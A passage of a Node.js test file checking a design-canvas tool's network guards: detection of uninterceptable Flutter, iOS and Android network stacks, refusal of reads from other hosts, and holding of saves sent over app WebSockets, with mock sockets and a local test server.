/**
 * The wave 3b security fixes:
 *
 *   M1  the device explorer's saves gate: Flutter and iOS answer per project (`abortsWritesFor`), false when the app uses a
 *       stack the canvas's part inside it cannot see; Android counts as protected only when every OkHttp client it builds carries
 *       the interceptor and no other HTTP stack is named
 *   L1  data from other hosts is refused whatever the writes setting is, and on Open in a person's own browser too
 *   L2  while writes are refused, a save sent over a socket to the app's own host (GraphQL over a socket, Phoenix and LiveView,
 *       Socket.IO, Blazor, Meteor, Action Cable) is held and counted, as an HTTP write is
 *   L3  the Flutter VM service is reached on this machine only, and a device id is checked and quoted in the printed run command
 *   L4  an enum value the app reports reaches generated Kotlin only as a known constant
 *
 *   node --test tool/tests/security-wave3b.test.mjs
 *
 * The browser tests run when CANVAS_TEST_PROJECT names a project that has playwright.
 */
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { mkdirSync, mkdtempSync, readFileSync, realpathSync, rmSync, writeFileSync } from "node:fs";
import { createServer } from "node:http";
import { createRequire } from "node:module";
import { tmpdir } from "node:os";
import path from "node:path";
import { after, test } from "node:test";
import { fileURLToPath } from "node:url";

import { openContext, writeGuardSummary } from "../browser-guards.mjs";
import { flutterRunCommand, vmServiceUrl } from "../drivers/flutter.mjs";
import { writesGate } from "../explore-device.mjs";
import { kotlinIndex } from "../lang/kotlin.mjs";
import * as network from "../network.mjs";
import * as android from "../platforms/android.mjs";
import * as flutter from "../platforms/flutter.mjs";
import { adapterFor } from "../platforms/index.mjs";
import * as ios from "../platforms/ios.mjs";
import { openData, withReplay } from "../server/proxy.mjs";

const HERE = path.dirname(fileURLToPath(import.meta.url));
const SKILL = path.resolve(HERE, "..", "..");
const REPLAY = readFileSync(path.join(SKILL, "tool", "server", "open-replay.js"), "utf8");
const PROJECT = process.env.CANVAS_TEST_PROJECT;
const needsProject = (name, run) =>
  PROJECT ? test(name, { timeout: 120_000 }, run) : test(name, { skip: "set CANVAS_TEST_PROJECT to a project that has playwright to run this test" }, run);

const { parseNetwork } = network;

const made = [];
after(() => {
  for (const dir of made) rmSync(dir, { recursive: true, force: true });
});
function project(files = {}) {
  const root = realpathSync(mkdtempSync(path.join(tmpdir(), "security-wave3b-")));
  made.push(root);
  for (const [rel, text] of Object.entries(files)) {
    mkdirSync(path.dirname(path.join(root, rel)), { recursive: true });
    writeFileSync(path.join(root, rel), text);
  }
  return root;
}

/* ------------------------------------------------------------------ M1: Flutter */

const pubspec = (deps = []) => `name: shop
environment:
  sdk: ^3.8.0
dependencies:
  flutter:
    sdk: flutter
  http: ^1.2.0
${deps.map((one) => `  ${one}: any`).join("\n")}
`;
const DART_MAIN = `import 'package:flutter/material.dart';
import 'package:http/http.dart' as http;

void main() => runApp(const ShopApp());

Future<void> save() => http.post(Uri.parse('https://api.shop.test/orders'));
`;
const flutterApp = ({ deps = [], main = DART_MAIN, more = {} } = {}) => project({ "pubspec.yaml": pubspec(deps), "lib/main.dart": main, ...more });

test("M1 Flutter: the platform no longer claims aborted saves; the project answers, true for an app whose requests all go through dart:io", async () => {
  const root = flutterApp();
  const adapter = await adapterFor(root, { settings: null });
  assert.equal(adapter.id, "flutter");
  assert.equal(adapter.capabilities.abortsWrites, false, "the gate asks the project");
  assert.equal(typeof adapter.abortsWritesFor, "function");
  assert.equal(adapter.abortsWritesFor(root), true, "package:http's default client is dart:io's HttpClient, which the canvas sees");
  assert.doesNotThrow(() => writesGate({ capabilities: adapter.capabilities, settings: {}, root, adapter }));
});

test("M1 Flutter: an app naming a stack the canvas cannot see is explored only after backendSafe", async () => {
  for (const dep of ["cloud_firestore", "firebase_database", "firebase_auth", "grpc", "cupertino_http", "cronet_http", "web_socket_channel", "socket_io_client", "native_dio_adapter", "dio_http2_adapter"]) {
    const root = flutterApp({ deps: [dep] });
    assert.equal(flutter.abortsWritesFor(root), false, dep);
    const adapter = await adapterFor(root, { settings: null });
    assert.throws(() => writesGate({ capabilities: adapter.capabilities, settings: {}, root, adapter }), /"backendSafe": true/, dep);
    assert.doesNotThrow(() => writesGate({ capabilities: adapter.capabilities, settings: { backendSafe: true }, root, adapter }), dep);
  }
});

test("M1 Flutter: an app that sets its own HttpOverrides, or builds a client that skips dart:io, is not protected", () => {
  const cases = {
    "HttpOverrides.global": "void main() {\n  HttpOverrides.global = PinnedOverrides();\n  runApp(const ShopApp());\n}\n",
    "HttpOverrides.runZoned": "void main() => HttpOverrides.runZoned(() => runApp(const ShopApp()), createHttpClient: (c) => HttpClient(context: c));\n",
    "a dart:io WebSocket": "Future<void> live() async { final socket = await WebSocket.connect('wss://api.shop.test/live'); socket.add('save'); }\n",
    "a raw socket": "Future<void> raw() async { await Socket.connect('api.shop.test', 443); }\n",
    "a Cupertino client": "final client = CupertinoClient.defaultSessionConfiguration();\n",
    "a dio adapter": "void setUp(Dio dio) { dio.httpClientAdapter = NativeAdapter(); }\n",
  };
  for (const [name, code] of Object.entries(cases)) assert.equal(flutter.abortsWritesFor(flutterApp({ more: { "lib/net.dart": code } })), false, name);
  assert.equal(flutter.abortsWritesFor(flutterApp({ more: { "lib/net.dart": "void setUp(Dio dio) { dio.httpClientAdapter = IOHttpClientAdapter(); }\n" } })), true, "dio's dart:io adapter is seen");
  assert.equal(flutter.abortsWritesFor(flutterApp({ more: { "lib/net.dart": "// HttpOverrides.global = Pinned(); is set in tests only\nconst note = 'WebSocket.connect(';\n" } })), true, "comments and strings are not code");
  assert.equal(flutter.abortsWritesFor(flutterApp({ more: { "design-canvas/flutter/design_canvas.dart": "void install() { HttpOverrides.global = Canvas(); }\n" } })), true, "the canvas's own override is not the app's");
});

/* ------------------------------------------------------------------ M1: iOS */

const SHOP_APP = `import SwiftUI

@main
struct ShopApp: App {
  var body: some Scene { WindowGroup { Text("Shop") } }
}

func save() async throws {
  var request = URLRequest(url: URL(string: "https://api.shop.test/orders")!)
  request.httpMethod = "POST"
  _ = try await URLSession.shared.data(for: request)
}
`;
const iosApp = (more = {}) => project({ "Shop.xcodeproj/project.pbxproj": "// !$*UTF8*$!\n{\n}\n", "Shop/ShopApp.swift": SHOP_APP, ...more });

test("M1 iOS: the platform no longer claims aborted saves; the project answers, true for an app on URLSession's shared and default sessions", async () => {
  const root = iosApp();
  const adapter = await adapterFor(root, { settings: {} });
  assert.equal(adapter.id, "ios");
  assert.equal(adapter.capabilities.abortsWrites, false, "the gate asks the project");
  assert.equal(typeof adapter.abortsWritesFor, "function");
  assert.equal(adapter.abortsWritesFor(root), true);
  assert.equal(ios.abortsWritesFor(iosApp({ "Shop/Net.swift": "let session = URLSession(configuration: .default)\nlet quiet = URLSession(configuration: .ephemeral)\n" })), true, "the default and ephemeral configurations are covered");
  assert.doesNotThrow(() => writesGate({ capabilities: adapter.capabilities, settings: {}, root, adapter }));
});

test("M1 iOS: Firebase, gRPC, a WebSocket task, a background session or Network.framework mean the explorer asks for backendSafe", async () => {
  const cases = {
    "Podfile Firebase": { Podfile: "platform :ios, '17.0'\ntarget 'Shop' do\n  pod 'FirebaseFirestore'\nend\n" },
    "Podfile.lock gRPC": { "Podfile.lock": "PODS:\n  - gRPC-Core (1.62.0)\n" },
    "Package.resolved Firebase": { "Shop.xcodeproj/project.xcworkspace/xcshareddata/swiftpm/Package.resolved": '{ "pins": [{ "identity": "firebase-ios-sdk", "location": "https://github.com/firebase/firebase-ios-sdk" }] }\n' },
    "a package reference in the project": { "Shop.xcodeproj/project.pbxproj": '// !$*UTF8*$!\n{\n\t\tA1 /* XCRemoteSwiftPackageReference "grpc-swift" */ = {\n\t\t\trepositoryURL = "https://github.com/grpc/grpc-swift";\n\t\t};\n}\n' },
    "Package.swift": { "Package.swift": '// swift-tools-version:5.9\nlet package = Package(name: "Shop", dependencies: [.package(url: "https://github.com/firebase/firebase-ios-sdk", from: "11.0.0")])\n' },
    "import FirebaseFirestore": { "Shop/Store.swift": "import FirebaseFirestore\n" },
    "a WebSocket task": { "Shop/Live.swift": "let task = URLSession.shared.webSocketTask(with: URL(string: \"wss://api.shop.test/live\")!)\n" },
    "URLSessionWebSocketTask": { "Shop/Live.swift": "var task: URLSessionWebSocketTask?\n" },
    "a background session": { "Shop/Upload.swift": "let config = URLSessionConfiguration.background(withIdentifier: \"uploads\")\n" },
    "a plain configuration": { "Shop/Net.swift": "let config = URLSessionConfiguration()\n" },
    "Network.framework": { "Shop/Raw.swift": "import Network\nlet connection = NWConnection(host: \"api.shop.test\", port: 443, using: .tls)\n" },
  };
  for (const [name, files] of Object.entries(cases)) {
    const root = iosApp(files);
    assert.equal(ios.abortsWritesFor(root), false, name);
    const adapter = await adapterFor(root, { settings: {} });
    assert.throws(() => writesGate({ capabilities: adapter.capabilities, settings: {}, root, adapter }), /"backendSafe": true/, name);
  }
  assert.equal(ios.abortsWritesFor(iosApp({ "Shop/Reach.swift": "import Network\nlet monitor = NWPathMonitor()\n" })), true, "watching reachability sends nothing");
  assert.equal(ios.abortsWritesFor(iosApp({ "Shop/Note.swift": "// NWConnection is not used here\nlet word = \"webSocketTask(with:\"\n" })), true, "comments and strings are not code");
});

/* ------------------------------------------------------------------ M1: Android */

const ANDROID_BUILD = (deps = []) =>
  `plugins { id("com.android.application") }\nandroid { namespace = "com.example.trips"\n buildFeatures { compose = true } }\ndependencies {\n implementation("com.squareup.okhttp3:okhttp:4.12.0")\n${deps.map((one) => ` implementation("${one}")`).join("\n")}\n}\n`;
const HOOK = "    .addInterceptor(designcanvas.CanvasOkHttp.interceptor) // design-canvas:local";
const androidApp = ({ deps = [], files = {} } = {}) =>
  project({ "settings.gradle.kts": 'include(":app")\n', "app/build.gradle.kts": ANDROID_BUILD(deps), ...Object.fromEntries(Object.entries(files).map(([rel, text]) => [`app/src/main/java/com/example/trips/${rel}`, text])) });
const API = (hooked = true) => `package com.example.trips\n\nimport okhttp3.OkHttpClient\n\nval client = OkHttpClient.Builder()\n${hooked ? `${HOOK}\n` : ""}    .build()\n`;

test("M1 Android: protected only when every OkHttp client the app builds carries the interceptor", () => {
  assert.equal(android.abortsWritesFor(androidApp({ files: { "Api.kt": API(true) } })), true, "one client, hooked");
  assert.equal(android.abortsWritesFor(androidApp({ files: { "Api.kt": API(true), "Uploads.kt": "package com.example.trips\n\nval uploads = okhttp3.OkHttpClient.Builder()\n    .build()\n" } })), false, "a second client without it");
  assert.equal(android.abortsWritesFor(androidApp({ files: { "Api.kt": API(true), "Plain.kt": "package com.example.trips\n\nval plain = okhttp3.OkHttpClient()\n" } })), false, "a client made with no builder");
  assert.equal(android.abortsWritesFor(androidApp({ files: { "Api.kt": API(true), "Derived.kt": "package com.example.trips\n\nval slow = client.newBuilder().build()\n" } })), true, "a client derived from the hooked one keeps its interceptors");
  assert.equal(android.abortsWritesFor(androidApp({ files: { "Api.kt": API(true), "Legacy.java": "package com.example.trips;\n\nclass Legacy { okhttp3.OkHttpClient c = new okhttp3.OkHttpClient.Builder().build(); }\n" } })), false, "a Java client without it");
  assert.equal(android.abortsWritesFor(androidApp({ files: { "Api.kt": API(true), "Rest.kt": "package com.example.trips\n\nval retrofit = retrofit2.Retrofit.Builder()\n    .baseUrl(\"https://api.trips.test/\")\n    .build()\n" } })), false, "a Retrofit with no client of the app's makes its own");
  assert.equal(android.abortsWritesFor(androidApp({ files: { "Api.kt": API(true), "Rest.kt": "package com.example.trips\n\nval retrofit = retrofit2.Retrofit.Builder()\n    .client(client)\n    .baseUrl(\"https://api.trips.test/\")\n    .build()\n" } })), true, "a Retrofit given the hooked client");
  assert.equal(android.abortsWritesFor(androidApp({ files: { "Api.kt": API(true), "Live.kt": "package com.example.trips\n\nfun live() = client.newWebSocket(okhttp3.Request.Builder().url(\"wss://api.trips.test\").build(), Listener())\n" } })), false, "a socket's messages never meet an interceptor");
  assert.equal(android.abortsWritesFor(androidApp({ files: { "Api.kt": `// OkHttpClient.Builder() lives in Api.kt\n${API(true)}` } })), true, "a comment is not a client");
});

test("M1 Android: an app that also names Ktor, Volley, Firebase, gRPC, Cronet or Apollo is not protected by the interceptor alone", () => {
  for (const dep of ["io.ktor:ktor-client-android:2.3.0", "com.android.volley:volley:1.2.1", "com.google.firebase:firebase-firestore:25.0.0", "io.grpc:grpc-okhttp:1.62.0", "org.chromium.net:cronet-embedded:119.0.0", "com.apollographql.apollo3:apollo-runtime:3.8.0"])
    assert.equal(android.abortsWritesFor(androidApp({ deps: [dep], files: { "Api.kt": API(true) } })), false, dep);
  const catalog = project({
    "settings.gradle.kts": 'include(":app")\n',
    "app/build.gradle.kts": 'plugins { id("com.android.application") }\nandroid { namespace = "com.example.trips" }\ndependencies { implementation(libs.okhttp)\n implementation(libs.firebase.firestore) }\n',
    "gradle/libs.versions.toml": '[libraries]\nokhttp = { module = "com.squareup.okhttp3:okhttp", version = "4.12.0" }\nfirebase-firestore = { module = "com.google.firebase:firebase-firestore" }\n',
    "app/src/main/java/com/example/trips/Api.kt": API(true),
  });
  assert.equal(android.abortsWritesFor(catalog), false, "named through the version catalog");
});

test("M1 Android: the install plan names every client after the first that still needs the interceptor", () => {
  const root = androidApp({ files: { "Api.kt": API(false), "Uploads.kt": "package com.example.trips\n\nval uploads = okhttp3.OkHttpClient.Builder()\n    .build()\n" } });
  const plan = android.installPlan({ root, skill: SKILL, needs: {} });
  assert.ok(plan.todo.some((line) => /OkHttpClient\.Builder\(\).*Uploads\.kt|Uploads\.kt.*OkHttpClient\.Builder\(\)/.test(line)), plan.todo.join("\n"));
});

/* ------------------------------------------------------------------ L1: reads refused whatever the writes setting is */

const fakeRoute = (url, { method = "GET", type = "fetch" } = {}) => {
  const calls = [];
  return {
    calls,
    request: () => ({ url: () => url, method: () => method, resourceType: () => type, postData: () => null, frame: () => null, headers: () => ({}) }),
    abort: async (reason) => calls.push(`abort ${reason}`),
    fallback: async () => calls.push("fallback"),
  };
};
function fakeBrowser() {
  const context = { routes: [], sockets: [] };
  context.route = async (pattern, handler) => context.routes.push(handler);
  context.routeWebSocket = async (pattern, handler) => context.sockets.push({ pattern, handler });
  return { context, browser: { newContext: async (options) => Object.assign(context, { options }) } };
}

test("L1: a canvas that lets writes through still refuses data from other hosts, and its service workers are blocked so none escapes", async () => {
  parseNetwork([{ writes: "allow" }], "the canvas", { canvas: true });
  try {
    const { context, browser } = fakeBrowser();
    await openContext(browser, {}, { who: "test", origin: "http://127.0.0.1:3000" });
    assert.equal(context.routes.length, 1, "the read guard is on");
    assert.equal(context.options.serviceWorkers, "block");
    const route = context.routes[0];
    const third = fakeRoute("https://api.rates.test/v1/usd");
    await route(third);
    assert.deepEqual(third.calls, ["abort internetdisconnected"], "a read from another host is refused");
    const save = fakeRoute("http://127.0.0.1:3000/api/orders", { method: "POST" });
    await route(save);
    assert.deepEqual(save.calls, ["fallback"], "a write to the app goes through, as the canvas declared");
    const own = fakeRoute("http://127.0.0.1:3000/api/orders");
    await route(own);
    assert.deepEqual(own.calls, ["fallback"]);
    assert.equal(context.sockets.length, 1);
    assert.equal(context.sockets[0].pattern(new URL("wss://live.rates.test/ticks")), true, "a socket to another host is refused");
    assert.equal(context.sockets[0].pattern(new URL("ws://127.0.0.1:3000/live/websocket?vsn=2.0.0")), false, "the app's own socket is left alone while writes are allowed");
  } finally {
    parseNetwork([], "the canvas", { canvas: true });
  }
});

test("L2: while writes are held, a socket to another address than the app's is never left open unwatched", async () => {
  parseNetwork([], "the canvas", { canvas: true });
  const { context, browser } = fakeBrowser();
  await openContext(browser, {}, { who: "test", origin: "http://127.0.0.1:3000" });
  assert.equal(context.sockets.length, 1);
  const { pattern, handler } = context.sockets[0];
  /* The app's own reload socket is left alone; its own socket in a protocol whose saves can be read is watched. */
  assert.equal(pattern(new URL("ws://127.0.0.1:3000/_next/webpack-hmr")), false);
  assert.equal(pattern(new URL("ws://127.0.0.1:3000/live/websocket?vsn=2.0.0")), true);
  /* Another local port is another address: it is routed whatever its protocol, since a save can travel over it. */
  assert.equal(pattern(new URL("ws://127.0.0.1:4000/plain")), true, "a socket to another local port is taken");
  assert.equal(pattern(new URL("ws://localhost:4000/graphql")), true);
  const fakeSocket = (url) => {
    const calls = [];
    return { calls, url: () => url, close: async () => calls.push("close"), connectToServer: () => (calls.push("connect"), { onMessage() {}, send() {}, close() {} }), onMessage() {}, send() {}, onClose() {} };
  };
  const plain = fakeSocket("ws://127.0.0.1:4000/plain");
  await handler(plain);
  assert.deepEqual(plain.calls, ["close"], "a socket to another address in a protocol whose saves cannot be read is closed");
  const watched = fakeSocket("ws://localhost:4000/graphql");
  await handler(watched);
  assert.ok(!watched.calls.includes("close"), "a socket to another address in a readable protocol stays, with its saves held");
});

test("L1: trap 65 says where the refusal holds, and names phone runs as not covered", () => {
  const traps = readFileSync(path.join(SKILL, "references", "traps.md"), "utf8");
  const entry = /## 65\.[\s\S]*?(?=\n## |\n---)/.exec(traps)?.[0] ?? "";
  assert.ok(entry, "trap 65 is there");
  assert.doesNotMatch(entry, /During explore, capture, the check and Open, a fetch/, "the old sentence that promised more than the code did");
  assert.match(entry, /Open/);
  assert.match(entry, /whatever the canvas says about writes|writes: "allow"/);
  assert.match(entry, /phone/i);
  assert.match(entry, /not covered|does not cover|not refused/i);
});

/* ------------------------------------------------------------------ L1: Open in a person's own browser */

test("L1 Open: the replay is given the hosts the page may read from: the app's, the other apps' and allowReads", () => {
  const canvasDir = path.join(project(), "design-canvas");
  mkdirSync(canvasDir);
  const data = openData({
    canvasDir,
    settings: { appUrl: "http://app.shop.test:3000", apps: { original: "http://localhost:3101" }, allowReads: ["api.staging.shop.test", "cdn.shop.test:8443"] },
    appUrl: "http://app.shop.test:3000",
    frame: { slug: "shop", declaration: {}, screen: { id: "home", route: "/" } },
  });
  assert.deepEqual(data.reads, { own: ["app.shop.test", "localhost"], allowed: ["api.staging.shop.test", "cdn.shop.test:8443"] });
});

needsProject("L1 Open: in a person's browser, a read from another host is refused unless a frame rule answers it or the host is the app's or listed", async () => {
  const { chromium } = createRequire(path.join(PROJECT, "package.json"))("playwright");
  const browser = await chromium.launch();
  const sent = [];
  try {
    const page = await browser.newPage();
    const html = `<!doctype html><html><head></head><body><p id="out"></p><script>
      window.results = {};
      const tryFetch = (key, url) => fetch(url).then((r) => r.text()).then((t) => (results[key] = 'sent ' + t), () => (results[key] = 'refused'));
      const tryXhr = (key, url) => new Promise((done) => { const x = new XMLHttpRequest(); x.open('GET', url); x.onload = () => { results[key] = 'sent ' + x.responseText; done(); }; x.onerror = () => { results[key] = 'refused'; done(); }; x.send(); });
      const trySocket = (key, url) => new Promise((done) => { try { const s = new WebSocket(url); s.onopen = () => { results[key] = 'open'; done(); }; s.onerror = () => { results[key] = 'refused'; done(); }; } catch (e) { results[key] = 'threw'; done(); } });
      const tryStream = (key, url) => new Promise((done) => { const s = new EventSource(url); s.onerror = () => { results[key] = s.readyState === 2 ? 'refused' : 'error'; s.close(); done(); }; s.onopen = () => { results[key] = 'open'; done(); }; });
      window.run = () => Promise.all([
        tryFetch('rates', 'https://rates.bank.test/v1/usd'),
        tryFetch('answered', 'https://rates.bank.test/v1/answered'),
        tryFetch('app', 'https://app.shop.test/api/orders'),
        tryFetch('listed', 'https://api.staging.shop.test/v1/items'),
        tryFetch('own', '/api/own'),
        tryXhr('xhr', 'https://rates.bank.test/v1/xhr'),
        trySocket('socket', 'wss://live.bank.test/ticks'),
        tryStream('stream', 'https://events.bank.test/stream'),
      ]).then(() => results);
    </script></body></html>`;
    const data = { steps: [], network: [{ kind: "answer", op: "/v1/answered", data: { rate: 40 } }], reads: { own: ["app.shop.test"], allowed: ["api.staging.shop.test"] } };
    await page.route("**/*", async (route) => {
      const url = new URL(route.request().url());
      if (url.host === "localhost:9" && url.pathname === "/") return route.fulfill({ contentType: "text/html", body: withReplay(html, data) });
      sent.push(`${url.host}${url.pathname}`);
      return route.fulfill({ contentType: "application/json", headers: { "access-control-allow-origin": "*" }, body: '{"live":true}' });
    });
    await page.goto("http://localhost:9/");
    const results = await page.evaluate(() => window.run());
    assert.equal(results.rates, "refused");
    assert.equal(results.answered, 'sent {"rate":40}', "a frame rule answers first");
    assert.equal(results.app, 'sent {"live":true}', "the app's own host");
    assert.equal(results.listed, 'sent {"live":true}', "a host in allowReads");
    assert.equal(results.own, 'sent {"live":true}', "the page's own address");
    assert.equal(results.xhr, "refused");
    assert.notEqual(results.socket, "open");
    assert.equal(results.stream, "refused");
    assert.deepEqual(sent.sort(), ["api.staging.shop.test/v1/items", "app.shop.test/api/orders", "localhost:9/api/own"], "nothing reached another host");
    assert.ok((await page.evaluate(() => window.__designCanvasReplay.refused)) >= 4, "the replay counts what it refused");
  } finally {
    await browser.close();
  }
});

/* ------------------------------------------------------------------ L2: saves sent over the app's own socket */

test("L2: the sockets whose messages the guard reads, by their address", () => {
  const watched = (url) => network.socketWatched(new URL(url));
  for (const url of [
    "ws://localhost:4000/live/websocket?vsn=2.0.0",
    "ws://localhost:4000/socket/websocket?vsn=2.0.0&token=x",
    "ws://localhost:3000/socket.io/?EIO=4&transport=websocket",
    "ws://localhost:3000/realtime/?EIO=4&transport=websocket",
    "wss://app.shop.test/graphql",
    "ws://localhost:8080/v1/graphql",
    "ws://localhost:4000/subscriptions",
    "ws://localhost:5000/_blazor?id=abc",
    "ws://localhost:3000/websocket",
    "ws://localhost:3000/sockjs/123/abc/websocket",
    "ws://localhost:3000/cable",
  ])
    assert.equal(watched(url), true, url);
  for (const url of ["ws://localhost:3000/_next/webpack-hmr", "ws://localhost:5173/?token=abc", "ws://localhost:3000/ws", "ws://localhost:4200/ng-cli-ws", "ws://localhost:8081/hot"]) assert.equal(watched(url), false, url);
});

test("L2: a message is held when it reads as a save in its protocol, and passes when it reads, joins or keeps the line open", () => {
  const verdict = (url, message) => network.socketWriteVerdict(new URL(url), message);
  const gql = "ws://localhost:4000/graphql";
  assert.deepEqual(verdict(gql, JSON.stringify({ type: "connection_init", payload: {} })), { write: false });
  assert.deepEqual(verdict(gql, JSON.stringify({ id: "1", type: "subscribe", payload: { query: "subscription Ticks { t }" } })), { write: false });
  assert.deepEqual(verdict(gql, JSON.stringify({ id: "1", type: "subscribe", payload: { query: "query Q { a }" } })), { write: false });
  const saved = verdict(gql, JSON.stringify({ id: "7", type: "subscribe", payload: { query: "mutation SaveOrder { save }" } }));
  assert.equal(saved.write, true);
  assert.equal(saved.label, "mutation SaveOrder (socket localhost:4000/graphql)");
  assert.deepEqual(JSON.parse(saved.reply), { id: "7", type: "error", payload: [{ message: "The capture held this save" }] }, "graphql-ws gets an error for the id");
  const legacy = verdict(gql, JSON.stringify({ id: "3", type: "start", payload: { operationName: "Persisted", extensions: { persistedQuery: {} } } }));
  assert.equal(legacy.write, true, "an operation whose type cannot be read may be a save");
  assert.deepEqual(JSON.parse(legacy.reply), { id: "3", type: "error", payload: { message: "The capture held this save" } }, "subscriptions-transport-ws's error shape");

  const live = "ws://localhost:4000/live/websocket?vsn=2.0.0";
  for (const event of ["phx_join", "phx_leave", "heartbeat", "live_patch"]) assert.deepEqual(verdict(live, JSON.stringify(["4", "5", "lv:phx-1", event, {}])), { write: false }, event);
  const click = verdict(live, JSON.stringify(["4", "9", "lv:phx-1", "event", { type: "click", event: "delete_trip", value: { id: "1" } }]));
  assert.equal(click.write, true);
  assert.equal(click.label, "event delete_trip (socket localhost:4000/live/websocket)");
  assert.deepEqual(JSON.parse(click.reply), ["4", "9", "lv:phx-1", "phx_reply", { status: "error", response: { reason: "The capture held this save" } }]);
  const v1 = verdict("ws://localhost:4000/socket/websocket?vsn=1.0.0", JSON.stringify({ topic: "room:1", event: "new_msg", payload: { body: "hi" }, ref: "2" }));
  assert.equal(v1.write, true);
  assert.deepEqual(JSON.parse(v1.reply), { topic: "room:1", event: "phx_reply", payload: { status: "error", response: { reason: "The capture held this save" } }, ref: "2" });
  assert.equal(verdict("ws://localhost:4000/socket/websocket?vsn=1.0.0", JSON.stringify({ topic: "phoenix", event: "heartbeat", payload: {}, ref: "3" })).write, false);

  const io = "ws://localhost:3000/socket.io/?EIO=4&transport=websocket";
  for (const message of ["2", "3", "40", '40{"token":"x"}', "40/admin,", '43["ok"]']) assert.deepEqual(verdict(io, message), { write: false }, message);
  assert.equal(verdict(io, '42["saveOrder",{"id":1}]').label, "emit saveOrder (socket localhost:3000/socket.io/)");
  assert.equal(verdict(io, '42/admin,17["deleteUser",3]').label, "emit deleteUser (socket localhost:3000/socket.io/)");
  const binary = verdict(io, '451-["upload",{"_placeholder":true,"num":0}]');
  assert.equal(binary.write, true);
  assert.equal(binary.attachments, 1, "its binary parts that follow are held with it");

  const blazor = "ws://localhost:5000/_blazor?id=abc";
  const record = (target) => `${JSON.stringify({ type: 1, target, arguments: [] })}\u001e`;
  for (const target of ["StartCircuit", "ConnectCircuit", "OnRenderCompleted", "OnLocationChanged", "EndInvokeJSFromDotNet"]) assert.deepEqual(verdict(blazor, record(target)), { write: false }, target);
  assert.equal(verdict(blazor, `{"protocol":"json","version":1}\u001e`).write, false, "the handshake");
  assert.equal(verdict(blazor, record("DispatchBrowserEvent")).label, "DispatchBrowserEvent (socket localhost:5000/_blazor)");
  assert.equal(verdict(blazor, Buffer.concat([Buffer.from([0x95, 0x01, 0x80, 0xc0]), Buffer.from([0xb4]), Buffer.from("DispatchBrowserEvent")])).write, true, "the MessagePack form names its target in plain bytes");
  assert.equal(verdict(blazor, Buffer.concat([Buffer.from([0x95, 0x01, 0x80, 0xc0]), Buffer.from([0xb1]), Buffer.from("OnRenderCompleted")])).write, false);

  assert.equal(verdict("ws://localhost:3000/websocket", JSON.stringify({ msg: "method", method: "orders.insert", params: [], id: "1" })).label, "method orders.insert (socket localhost:3000/websocket)");
  assert.equal(verdict("ws://localhost:3000/websocket", JSON.stringify({ msg: "sub", name: "orders", id: "2" })).write, false);
  assert.equal(verdict("ws://localhost:3000/cable", JSON.stringify({ command: "message", identifier: '{"channel":"ChatChannel"}', data: '{"action":"speak","body":"hi"}' })).label, "perform speak (socket localhost:3000/cable)");
  assert.equal(verdict("ws://localhost:3000/cable", JSON.stringify({ command: "subscribe", identifier: '{"channel":"ChatChannel"}' })).write, false);
  assert.deepEqual(verdict("ws://localhost:3000/cable", "not json"), { write: false });
});

test("L2: a part of the socket's address listed in allowWrites lets its saves through", () => {
  network.allowWrites(["/live/websocket"]);
  try {
    assert.deepEqual(network.socketWriteVerdict(new URL("ws://localhost:4000/live/websocket?vsn=2.0.0"), JSON.stringify(["4", "9", "lv:phx-1", "event", { event: "save" }])), { write: false });
  } finally {
    network.allowWrites([]);
  }
});

function fakeSocket(url) {
  const toServer = [];
  const toPage = [];
  let fromPage = null;
  const server = { send: (message) => toServer.push(message), onMessage: () => undefined, close: async () => undefined, onClose: () => undefined };
  return {
    toServer,
    toPage,
    connected: () => fromPage !== null,
    url: () => url,
    connectToServer: () => server,
    onMessage: (handler) => (fromPage = handler),
    onClose: () => undefined,
    send: (message) => toPage.push(message),
    close: async () => undefined,
    deliver: (message) => fromPage(message),
  };
}

test("L2: while writes are refused, the guard sends the app's own socket on and holds its saves, counted with the HTTP writes", async () => {
  parseNetwork([], "the canvas", { canvas: true });
  const { context, browser } = fakeBrowser();
  await openContext(browser, {}, { who: "test", origin: "http://localhost:4000" });
  const { pattern, handler } = context.sockets[0];
  const url = "ws://localhost:4000/live/websocket?vsn=2.0.0";
  assert.equal(pattern(new URL(url)), true);
  assert.equal(pattern(new URL("ws://localhost:4000/_next/webpack-hmr")), false, "a dev server's reload socket is never routed");
  const socket = fakeSocket(url);
  await handler(socket);
  assert.equal(socket.connected(), true, "the socket reaches the app");
  socket.deliver(JSON.stringify(["4", "4", "lv:phx-1", "phx_join", {}]));
  socket.deliver(JSON.stringify(["4", "5", "lv:phx-1", "event", { type: "click", event: "delete_trip" }]));
  socket.deliver(JSON.stringify([null, "6", "phoenix", "heartbeat", {}]));
  assert.deepEqual(socket.toServer.map((one) => JSON.parse(one)[3]), ["phx_join", "heartbeat"], "the save never reaches the server");
  assert.equal(socket.toPage.length, 1, "the page is told it failed");
  assert.match(writeGuardSummary() ?? "", /event delete_trip \(socket localhost:4000\/live\/websocket\) x1/);

  const io = fakeSocket("ws://localhost:4000/socket.io/?EIO=4&transport=websocket");
  await handler(io);
  io.deliver("40");
  io.deliver('451-["upload",{"_placeholder":true,"num":0}]');
  io.deliver(Buffer.from([1, 2, 3]));
  io.deliver(Buffer.from([4, 5, 6]));
  assert.deepEqual(io.toServer.map((one) => (Buffer.isBuffer(one) ? [...one] : one)), ["40", [4, 5, 6]], "the held emit's binary part is held with it, the next one is not");
});

/** A WebSocket server on this machine that records every text message a client sends it. */
function socketServer() {
  const received = [];
  const server = createServer((req, res) => {
    res.setHeader("content-type", "text/html");
    res.end("<!doctype html><html><body>app</body></html>");
  });
  server.on("upgrade", (req, socket) => {
    const accept = createHash("sha1").update(`${req.headers["sec-websocket-key"]}258EAFA5-E914-47DA-95CA-C5AB0DC85B11`).digest("base64");
    socket.write(`HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: ${accept}\r\n\r\n`);
    let buffer = Buffer.alloc(0);
    socket.on("data", (chunk) => {
      buffer = Buffer.concat([buffer, chunk]);
      for (;;) {
        if (buffer.length < 2) return;
        const opcode = buffer[0] & 0x0f;
        let length = buffer[1] & 0x7f;
        let at = 2;
        if (length === 126) [length, at] = [buffer.readUInt16BE(2), 4];
        else if (length === 127) [length, at] = [Number(buffer.readBigUInt64BE(2)), 10];
        if (buffer.length < at + 4 + length) return;
        const mask = buffer.subarray(at, at + 4);
        const payload = Buffer.from(buffer.subarray(at + 4, at + 4 + length).map((byte, i) => byte ^ mask[i % 4]));
        buffer = buffer.subarray(at + 4 + length);
